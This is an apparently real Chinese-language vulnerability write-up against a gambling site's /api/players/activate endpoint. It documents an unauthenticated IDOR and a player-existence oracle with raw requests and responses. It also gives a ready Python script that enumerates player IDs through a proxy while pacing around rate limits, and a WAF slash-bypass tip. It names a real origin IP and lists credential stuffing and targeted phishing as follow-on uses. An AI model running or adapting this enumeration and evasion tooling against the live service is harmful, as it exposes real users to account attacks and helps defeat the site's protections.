# oreonbet /api/players/activate 未鉴权 + 跨账号 player_id 调用 + 存在性 oracle

## 结论
- `POST /api/players/activate` **零凭据**（无 Cookie、无 Authorization、无 CSRF token）即可调用。
- body 只认 `player_id`（字符串），**不与会话绑定** —— 传他人 player_id 同样 200，属 IDOR 形态的未授权「激活/触碰」原语。
- 存在/不存在返回 **200 / 404**，形成稳定玩家存在性 oracle，可按数字 id 空间枚举。
- 实测未见可观测副作用：调用后目标账号的 `/api/auth/me`（user_id/balance）、`/api/coupons/available` 券状态均与调用前一致，LAUNCH 券 redeem 仍 409 "your account is not valid"。**服务端内部是否落库未证，不要写成"越权改状态"。**

## 请求 / 回显（原始）

```
POST /api/players/activate HTTP/1.1
Host: <HOST>
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36
Content-Type: application/json

{"player_id":"<他人已存在id>"}
-> HTTP 200 {"success":true}

{"player_id":"999999999"}
-> HTTP 404 {"success":false,"error":"API error [404]: Unknown API error"}

{}
-> HTTP 400 {"success":false,"error":"player_id is required"}
```

限速：快速连发约第 4 次起统一 `429 {"success":false,"error":"Request blocked..."}`，需 ≥7~10s 间隔。

## 判定表

| 输入 | 状态码 | 含义 |
|---|---|---|
| 任意已存在 player_id（含他人） | 200 `{"success":true}` | 未鉴权 + 无归属校验，IDOR/未授权成立 |
| 不存在的 player_id | 404 `API error [404]` | 存在性 oracle 的负例 |
| 缺 player_id | 400 `player_id is required` | 入参契约：仅 player_id |
| 请求过密 | 429 `Request blocked` | 速率风控，非接口不可用 |

## 复现脚本

```python
#!/usr/bin/env python3
"""oreonbet /api/players/activate 未鉴权 + 玩家存在性 oracle
用法: python3 oreonbet_players_activate_oracle.py --host <HOST> --start 10000000 --end 10000100
仅做只读语义判定（activate 无可见副作用），严格限速，遇 429 退避。"""
import argparse, time, sys, requests

UA = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
      "(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36")

def post(s, host, body):
    url = f"https://{host}/api/players/activate"
    return s.post(url, json=body,
                  headers={"User-Agent": UA, "Content-Type": "application/json"},
                  timeout=20, allow_redirects=False)

def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--host", required=True)
    ap.add_argument("--start", type=int, required=True)
    ap.add_argument("--end", type=int, required=True)
    ap.add_argument("--delay", type=float, default=8.0)
    ap.add_argument("--proxy", default=None, help="http://127.0.0.1:21104 之类")
    a = ap.parse_args()

    s = requests.Session()
    s.trust_env = False
    if a.proxy:
        s.proxies = {"http": a.proxy, "https": a.proxy}

    # 契约与基线
    r = post(s, a.host, {}); time.sleep(a.delay)
    print("missing-param:", r.status_code, r.text[:120])

    alive = []
    for pid in range(a.start, a.end + 1):
        r = post(s, a.host, {"player_id": str(pid)})
        if r.status_code == 429:
            print("429 rate-limited, backoff 30s"); time.sleep(30); continue
        if r.status_code == 200:
            alive.append(pid); print("EXISTS", pid)
        elif r.status_code == 404:
            print("no", pid)
        else:
            print("??", pid, r.status_code, r.text[:80])
        time.sleep(a.delay)
    print("hit:", alive)

if __name__ == "__main__":
    main()
```

## 影响面与边界（实测）
- 可得：未授权对任意已存在玩家执行 activate 动作；可批量枚举真实 player_id（营销/撞库/定向钓鱼/后续越权目标选择的前置情报）。
- 未证：服务端是否写库、是否发放激活奖励、是否影响他人登录/风控。用 `GET /api/auth/me` + `/api/coupons/available` 前后对照，本次无差异。
- 因此定性 medium：oracle + 未授权原语，而非「改他人资金/状态」。

## 已知前置条件
1. 干净出口：直连源站 IP（本例 198.98.59.50）稳定 429，需住宅/平台代理出口（本例经 127.0.0.1:21104，出口 207.228.202.193）。
2. 浏览器 UA + `Content-Type: application/json`。
3. ≥7~10s 请求间隔（约第 4 次快速请求触发 429）。
4. 同目标边缘 WAF 按「HTTP 方法 + 精确路径」拦（见 kb: oreonbet-edge-exact-path-waf-slash-bypass-cashier）；本路径 POST 未被拦，若换路径被 403 可试尾斜杠/双斜杠变体。
